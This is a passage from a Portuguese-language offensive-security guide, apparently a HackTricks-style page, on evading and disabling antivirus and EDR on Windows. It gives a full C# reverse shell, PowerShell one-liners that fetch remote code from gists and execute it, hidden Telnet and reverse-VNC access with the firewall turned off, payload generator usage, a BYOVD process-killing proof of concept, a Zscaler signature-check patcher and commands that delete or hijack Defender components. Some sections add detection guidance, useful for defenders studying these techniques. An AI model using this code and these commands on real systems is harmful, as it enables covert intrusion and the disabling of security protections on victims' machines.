### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Verifique quais partes o Defender considera maliciosas**

Você pode usar o [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck), que **removerá partes do binário** até **descobrir qual parte o Defender** está detectando como maliciosa e isolá-la para você.\
Outra ferramenta que faz **a mesma coisa é** [**avred**](https://github.com/dobin/avred), com um serviço disponível na web em [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Servidor Telnet**

Até o Windows 10, todas as versões do Windows incluíam um **servidor Telnet** que podia ser instalado (como administrador) com o seguinte comando:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Faça com que ele **inicie** quando o sistema for iniciado e **execute-o** agora:

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Altere a porta do Telnet** (para ficar furtivo) e desative o firewall:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Baixe-o em: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (você quer os downloads dos binários, não o instalador)

**NO HOST**: Execute _**winvnc.exe**_ e configure o servidor:

- Ative a opção _Desativar ícone da bandeja_
- Defina uma senha em _Senha VNC_
- Defina uma senha em _Senha somente para visualização_

Em seguida, mova o binário _**winvnc.exe**_ e o arquivo **recém** criado _**UltraVNC.ini**_ para dentro da **vítima**

#### <span class="translation-source-anchor" id="reverse-connection"></span>**Conexão reversa**

O **invasor** deve **executar no** seu **host** o binário `vncviewer.exe -listen 5900` para que ele fique **preparado** para receber uma **conexão VNC** reversa. Em seguida, dentro da **vítima**: inicie o daemon winvnc `winvnc.exe -run` e execute `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**AVISO:** Para manter a discrição, você não deve fazer algumas coisas

- Não inicie `winvnc` se ele já estiver em execução, ou você acionará um [pop-up](https://i.imgur.com/1SROTTl.png). verifique se está em execução com `tasklist | findstr winvnc`
- Não inicie `winvnc` sem `UltraVNC.ini` no mesmo diretório, ou isso fará com que a [janela de configuração](https://i.imgur.com/rfMQWcf.png) seja aberta
- Não execute `winvnc -h` para obter ajuda, ou você acionará um [pop-up](https://i.imgur.com/oc18wcu.png)

### GreatSCT

Baixe em: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

Dentro do GreatSCT:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

Agora **inicie o listener** com `msfconsole -r file.rc` e **execute** o **payload XML** com:

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**O Defender atual encerrará o processo muito rapidamente.**

Para tarefas do MSBuild carregadas de uma DLL .NET pré-compilada, em vez de compiladas em linha, consulte [Tarefas pré-compiladas do MSBuild para .NET](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks).

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Compilando nosso próprio shell reverso

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>Primeiro shell reverso em C#

Compile-o com:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Use-o com:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>Compilador C#

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Download e execução automáticos:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

Lista de ofuscadores de C#: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Usando Python para criar injetores — exemplo:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>Outras ferramentas

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>Mais

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Traga seu próprio driver vulnerável (BYOVD) – eliminando AV/EDR a partir do espaço do kernel

Storm-2603 usou um pequeno utilitário de console conhecido como **Antivirus Terminator** para desativar as proteções de endpoint antes de instalar ransomware. A ferramenta traz seu **próprio driver vulnerável, mas assinado** , e o explora para executar operações privilegiadas no kernel que nem mesmo os serviços AV Protected-Process-Light (PPL) conseguem bloquear.<sup>[[12]](#references)</sup>

Principais conclusões
1. **Driver assinado**: o arquivo gravado no disco é `ServiceMouse.sys`, mas o binário é o driver legitimamente assinado `AToolsKrnl64.sys`, do “System In-Depth Analysis Toolkit” da Antiy Labs. Como o driver tem uma assinatura válida da Microsoft, ele é carregado mesmo quando o Driver-Signature-Enforcement (DSE) está habilitado.
2. **Instalação do serviço**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   A primeira linha registra o driver como um **serviço do kernel** e a segunda o inicia, tornando `\\.\ServiceMouse` acessível a partir do espaço do usuário.
3. **IOCTLs expostos pelo driver**
   | Código IOCTL | Recurso                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | Encerrar um processo arbitrário por PID (usado para eliminar serviços do Defender/EDR) |
   | `0x990000D0` | Excluir um arquivo arbitrário do disco |
   | `0x990001D0` | Descarregar o driver e remover o serviço |

   Prova de conceito mínima em C:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Por que funciona**: o BYOVD ignora completamente as proteções do modo de usuário; o código executado no kernel pode abrir processos *protegidos* , encerrá-los ou adulterar objetos do kernel, independentemente de PPL/PP, ELAM ou outros recursos de proteção.

Detecção / Mitigação
•  Habilite a lista de bloqueio de drivers vulneráveis da Microsoft (`HVCI`, `Smart App Control`) para que o Windows se recuse a carregar `AToolsKrnl64.sys`.
•  Monitore a criação de novos serviços de *kernel* e gere alertas quando um driver for carregado de um diretório com permissão de gravação para todos ou não estiver na lista de permissões.
•  Monitore identificadores do modo de usuário para objetos de dispositivo personalizados, seguidos de chamadas suspeitas a `DeviceIoControl`.

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Contornando as verificações de postura do Zscaler Client Connector por meio da aplicação de patches em binários no disco

O **Client Connector** da Zscaler aplica regras de postura do dispositivo localmente e depende do RPC do Windows para comunicar os resultados a outros componentes. Duas decisões de projeto frágeis tornam possível contorná-las completamente:

1. A avaliação da postura ocorre **inteiramente no lado do cliente** (um booleano é enviado ao servidor).
2. Os endpoints RPC internos apenas validam se o executável que se conecta está **assinado pela Zscaler** (por meio de `WinVerifyTrust`).<sup>[[11]](#references)</sup>

Ao **corrigir quatro binários assinados no disco** , ambos os mecanismos podem ser neutralizados:

| Binário | Lógica original corrigida | Resultado |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Sempre retorna `1`, então todas as verificações são aprovadas |
| `ZSAService.exe` | Chamada indireta para `WinVerifyTrust` | Substituída por NOP ⇒ qualquer processo (mesmo sem assinatura) pode se conectar aos pipes RPC |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | Substituída por `mov eax,1 ; ret` |
| `ZSATunnel.exe` | Verificações de integridade do túnel | Desviadas por curto-circuito |

Trecho mínimo do patcher:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Após substituir os arquivos originais e reiniciar a pilha de serviços:

* **Todas** as verificações de postura aparecem como **verdes/aprovadas**.
* Binários sem assinatura ou modificados podem abrir os endpoints RPC de named pipe (por exemplo, `\\RPC Control\\ZSATrayManager_talk_to_me`).
* O host comprometido obtém acesso irrestrito à rede interna definida pelas políticas da Zscaler.

Este estudo de caso demonstra como decisões de confiança puramente do lado do cliente e verificações simples de assinatura podem ser contornadas com algumas alterações de bytes.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Abuso da funcionalidade confiável de `BTR.sys` do Microsoft Defender

O driver de **Remoção na Inicialização** do Defender é um contraexemplo útil ao BYOVD clássico. `BTR.sys` é um componente legítimo de remediação, assinado pela Microsoft, sem vulnerabilidade de corrupção de memória nem interface IOCTL; após obter acesso de administrador e `SeLoadDriverPrivilege`, um operador pode, em vez disso, forjar sua transação privada de remediação e obter as operações pretendidas de arquivo/registro no Ring 0. Este é um **mecanismo de neutralização de AV/EDR após o comprometimento, não de acesso inicial nem de elevação de privilégios**, e o driver pode ser extraído do recurso `MpEngine.dll` `BOOTTIMETOOL` do próprio alvo, em vez de importar um driver chamativo de terceiros.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Preparação do driver de uso único

O Defender normalmente grava o recurso como um arquivo `[a-z]{8}.sys` aleatório e registra um serviço de kernel com nome semelhante. `DriverEntry` lê o valor `Args` do serviço, abre o ADS NTFS referenciado, descriptografa e valida a lista de ações, grava o feedback e retorna `0xC0000056` (`STATUS_DELETE_PENDING`) após a execução bem-sucedida, para que o driver seja descarregado em vez de permanecer residente. Um serviço forjado tem os seguintes valores característicos.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

O fluxo `:changelist` contém um único blob criptografado com RC4. As compilações analisadas reutilizam uma chave fixa de 256 bytes, portanto a criptografia não constitui uma barreira de autorização. Um texto simples válido contém um cabeçalho global de 24 bytes (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, CRC do cabeçalho e um ID de transação derivado do payload), seguido por um caminho de feedback UTF-16 terminado em nulo e qualquer número de itens. Cada item contém um cabeçalho de 16 bytes (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) mais dados específicos da ação, terminados em **exatamente quatro bytes NUL**. Cada região de cabeçalho/dados é verificada independentemente com o polinômio CRC-32 `0xEDB88320`, estado inicial `0xFFFFFFFF` e **sem XOR final** (`~CRC32`); o estado do CRC é reinicializado para cada região.<sup>[[36]](#references)[[37]](#references)</sup>

Os IDs de ação aceitos expõem estas primitivas do kernel.<sup>[[36]](#references)[[37]](#references)</sup>

| ID | Dados do item | Resultado |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Excluir um arquivo, inclusive um arquivo bloqueado |
| 2 | `[UTF-16 path]` | Remover um diretório vazio |
| 3 | `[Flags][source][destination]` | Mover um arquivo para um caminho protegido escolhido pelo atacante; um destino vazio significa excluir |
| 4 | `[Flags][key path]` | Excluir recursivamente uma chave do Registro |
| 5 | `[Flags][key path + "\\" + value]` | Excluir um valor do Registro |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Criar/atualizar um valor do Registro e criar caminhos de chave inexistentes |

Para as ações 5 e 6, o separador entre chave e valor transmitido é **duas barras invertidas consecutivas**; um caminho formatado convencionalmente não será dividido corretamente. O arquivo de feedback espelha em grande parte a solicitação, mas os quatro primeiros bytes de dados de cada item passam a conter seu `NTSTATUS` resultante. Nas ações 1 e 2, que não têm um campo de sinalizadores inicial, o BTR desloca o caminho para os quatro bytes reservados finais a fim de abrir espaço para esse status.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>Fluxo de trabalho do `BTR_CLI` e janela de inicialização antecipada

O [`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) implementa a cadeia completa: extrai `BTR.sys` do Defender local, cria `<random>.sys:changelist` e um fluxo de feedback, serializa/calcula os checksums/criptografa ações encadeadas, cria diretamente a chave de Registro do serviço e, em seguida, chama `NtLoadDriver` para `-trigger now` ou deixa-o como um driver iniciado pelo sistema para `-trigger boot`. O preparo direto no Registro evita o caminho normal do SCM `CreateServiceW` e, portanto, **não** gera o Event ID 7045 de instalação do serviço. Artefatos acionados na inicialização podem ser removidos posteriormente com `BTR_CLI.exe -cleanup <service_name>`.<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` não é utilizável porque o BTR realiza E/S de arquivo em `DriverEntry` antes que a pilha de armazenamento e o link `SystemRoot` estejam prontos. `Start=1`, junto com o grupo de alta prioridade `Boot Bus Extender`, é executado na Fase 1: O NTFS está disponível, mas muitos drivers de segurança de inicialização do sistema e serviços EDR em modo de usuário ainda não foram inicializados. Filtros de inicialização, como `WdFilter`, podem já estar carregados, mas o BTR pode remover seus binários ou a configuração do serviço antes da próxima inicialização e pode excluir executáveis de serviços antes que o SCM os inicie. O ELAM não fecha essa brecha porque o BTR é executado após a avaliação dos drivers de inicialização e possui uma assinatura válida da Microsoft.<sup>[[36]](#references)</sup>

Várias ações são executadas em uma única transação. A PoC antepõe a Ação 1 para o caminho codificado `\SystemRoot\Temp\BootClean.log`: o BTR cria esse log, depois processa sua própria solicitação de exclusão e o remove antes de descarregar. Isso reduz as evidências, enquanto colocar o feedback em `<random>.sys:<random>.dat` permite remover o driver e os dois fluxos juntos.<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>Correlações de alta relevância para detecção

Regras baseadas apenas em assinatura e a lista de bloqueio de drivers vulneráveis da Microsoft não abordam o abuso da funcionalidade prevista do BTR. Prefira estas correlações comportamentais, distinguindo a linhagem legítima do Defender de um iniciador arbitrário.<sup>[[36]](#references)</sup>

- **Sysmon 15:** a criação de `.sys:changelist` é universal no estágio do BTR. Um ADS `.dat` anexado ao mesmo `.sys` é especialmente suspeito, pois o Defender normalmente coloca o feedback em `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\`.
- **Sysmon 12/13 sem System 7045:** correlacione a criação direta de `HKLM\SYSTEM\CurrentControlSet\Services\<random>` contendo `Args=...:changelist` e `Group=Boot Bus Extender` sem um evento de instalação correspondente do SCM.
- **Sysmon 6 -> 23:** correlacione o carregamento de um driver BTR conhecido, proveniente de uma linhagem que não seja do Defender, com a exclusão subsequente de arquivos atribuída a `System`/PID 4, especialmente no caso de binários de segurança.
- **Sysmon 11 -> 23:** gere um alerta sobre a criação e exclusão rápidas de `\SystemRoot\Temp\BootClean.log` por `System`/PID 4.
- Restrinja e audite a atribuição/ativação de `SeLoadDriverPrivilege`; uma assinatura da Microsoft, por si só, não é suficiente para garantir confiança quando um driver de ferramenta de segurança é preparado por `cmd.exe`, PowerShell ou um processo desconhecido.

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>Abuso do Protected Process Light (PPL) para adulterar AV/EDR com LOLBINs

O Protected Process Light (PPL) impõe uma hierarquia de assinantes/níveis, de modo que somente processos protegidos com nível igual ou superior possam adulterar uns aos outros. Do ponto de vista ofensivo, se você puder iniciar legitimamente um binário habilitado para PPL e controlar seus argumentos, poderá converter uma funcionalidade benigna (por exemplo, registro em log) em uma primitiva de gravação restrita, uma primitiva de gravação respaldada por PPL contra diretórios protegidos usados por AV/EDR.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

O que faz um processo ser executado como PPL
- O EXE de destino (e quaisquer DLLs carregadas) deve ser assinado com um EKU compatível com PPL.
- O processo deve ser criado com CreateProcess usando os sinalizadores: `EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`.
- Deve ser solicitado um nível de proteção compatível com o assinante do binário (por exemplo, `PROTECTION_LEVEL_ANTIMALWARE_LIGHT` para assinantes antimalware, `PROTECTION_LEVEL_WINDOWS` para assinantes do Windows). Níveis incorretos causarão falha na criação.

Veja também uma introdução mais ampla a PP/PPL e à proteção do LSASS aqui:

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

Ferramentas de inicialização
- Auxiliar de código aberto: CreateProcessAsPPL (seleciona o nível de proteção e encaminha argumentos para o EXE de destino):
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- Padrão de uso:

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

Primitiva LOLBIN: ClipUp.exe
- O binário de sistema assinado `C:\Windows\System32\ClipUp.exe` inicia uma instância de si mesmo e aceita um parâmetro para gravar um arquivo de log em um caminho especificado pelo chamador.
- Quando iniciado como um processo PPL, a gravação do arquivo ocorre com a proteção PPL.
- O ClipUp não consegue analisar caminhos que contenham espaços; use caminhos curtos 8.3 para apontar para locais normalmente protegidos.

Auxiliares para caminhos curtos 8.3
- Listar nomes curtos: `dir /x` em cada diretório pai.
- Derivar o caminho curto no cmd: `for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

Cadeia de abuso (abstrata)
1) Inicie o LOLBIN compatível com PPL (ClipUp) com `CREATE_PROTECTED_PROCESS` usando um iniciador (por exemplo, CreateProcessAsPPL).
2) Passe o argumento de caminho do log do ClipUp para forçar a criação de um arquivo em um diretório protegido do AV (por exemplo, Defender Platform). Use nomes curtos 8.3, se necessário.
3) Se o binário de destino normalmente estiver aberto/bloqueado pelo AV enquanto estiver em execução (por exemplo, MsMpEng.exe), agende a gravação na inicialização, antes de o AV iniciar, instalando um serviço de início automático que seja executado de forma confiável mais cedo. Valide a ordem de inicialização com o Process Monitor (registro de inicialização).
4) Na reinicialização, a gravação protegida por PPL ocorre antes de o AV bloquear os binários, corrompendo o arquivo de destino e impedindo a inicialização.

Exemplo de execução (caminhos ocultados/encurtados por segurança):

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

Observações e restrições
- Não é possível controlar o conteúdo gravado pelo ClipUp, apenas o local; essa primitiva é adequada para corrupção, não para injeção precisa de conteúdo.
- Requer administrador local/SYSTEM para instalar/iniciar um serviço e uma janela de reinicialização.
- O momento é crucial: o destino não pode estar aberto; a execução durante a inicialização evita bloqueios de arquivo.

Detecções
- Criação do processo `ClipUp.exe` com argumentos incomuns, especialmente quando iniciado por processos-pai de iniciadores não convencionais, durante a inicialização ou próximo dela.
- Novos serviços configurados para iniciar automaticamente binários suspeitos e que iniciam consistentemente antes do Defender/AV. Investigue a criação/modificação de serviços antes de falhas na inicialização do Defender.
- Monitoramento da integridade de arquivos dos binários do Defender/dos diretórios Platform; criações/modificações inesperadas de arquivos por processos com sinalizadores de processo protegido.
- Telemetria ETW/EDR: procure processos criados com `CREATE_PROTECTED_PROCESS` e uso anômalo de níveis PPL por binários que não sejam de AV.

Medidas de mitigação
- WDAC/Integridade de Código: restrinja quais binários assinados podem ser executados como PPL e sob quais processos pai; bloqueie a invocação de ClipUp fora de contextos legítimos.
- Higiene de serviços: restrinja a criação/modificação de serviços de início automático e monitore a manipulação da ordem de inicialização.
- Certifique-se de que a proteção contra adulteração do Defender e as proteções de inicialização antecipada estejam ativadas; investigue erros de inicialização que indiquem corrupção de binários.
- Considere desativar a geração de nomes curtos 8.3 nos volumes que hospedam ferramentas de segurança, se isso for compatível com seu ambiente (teste cuidadosamente).

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>Adulteração do Microsoft Defender por meio do sequestro de symlink da pasta da versão da plataforma

O Windows Defender escolhe a plataforma a partir da qual é executado enumerando as subpastas em:
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

Ele seleciona a subpasta com a string de versão lexicograficamente mais alta (por exemplo, `4.18.25070.5-0`) e, em seguida, inicia os processos do serviço Defender a partir dela (atualizando os caminhos do serviço/Registro conforme necessário). Essa seleção confia nas entradas de diretório, incluindo pontos de nova análise de diretório (symlinks). Um administrador pode explorar isso para redirecionar o Defender para um caminho gravável pelo invasor e conseguir carregamento lateral de DLLs ou interromper o serviço.<sup>[[21]](#references)[[22]](#references)</sup>

Pré-requisitos
- Administrador local (necessário para criar diretórios/symlinks na pasta Platform)
- Capacidade de reiniciar o sistema ou acionar uma nova seleção da plataforma Defender (reinício do serviço na inicialização)
- São necessárias apenas ferramentas integradas (mklink)

Por que funciona
- O Defender bloqueia gravações em suas próprias pastas, mas sua seleção de plataforma confia nas entradas de diretório e escolhe a versão lexicograficamente mais alta sem validar se o destino resolve para um caminho protegido/confiável.

Passo a passo (exemplo)
1) Prepare um clone gravável da pasta da plataforma atual, por exemplo, `C:\TMP\AV`:
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) Crie um symlink de diretório com uma versão superior dentro de Platform, apontando para sua pasta:
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) Acione a seleção (recomenda-se reiniciar o sistema):
```cmd
shutdown /r /t 0
```
4) Verifique se MsMpEng.exe (WinDefend) está sendo executado a partir do caminho redirecionado:
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
Você deverá observar o novo caminho do processo em `C:\TMP\AV\` e a configuração do serviço/Registro refletindo essa localização.

Opções pós-exploração
- Carregamento lateral de DLL/execução de código: solte/substitua DLLs que o Defender carrega do diretório do aplicativo para executar código nos processos do Defender. Consulte a seção acima: [Carregamento lateral e proxy de DLL](#dll-sideloading--proxying).
- Encerramento/negação do serviço: remova o link simbólico da versão para que, na próxima inicialização, o caminho configurado não seja resolvido e o Defender não consiga iniciar:
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Observe que esta técnica não proporciona escalonamento de privilégios por si só; ela requer direitos de administrador.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>Hooking de API/IAT + falsificação da pilha de chamadas com PIC (no estilo Crystal Kit)

As equipes vermelhas podem transferir a evasão em tempo de execução do implante C2 para o próprio módulo de destino, interceptando sua Tabela de Endereços de Importação (IAT) e encaminhando APIs selecionadas por meio de código independente de posição (PIC) controlado pelo atacante. Isso generaliza a evasão para além da pequena superfície de APIs oferecida por muitos kits (por exemplo, CreateProcessA) e estende as mesmas proteções a BOFs e DLLs de pós-exploração.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Abordagem de alto nível
- Prepare um blob PIC junto ao módulo de destino usando um carregador reflexivo (anexado ou auxiliar). O PIC deve ser autocontido e independente de posição.
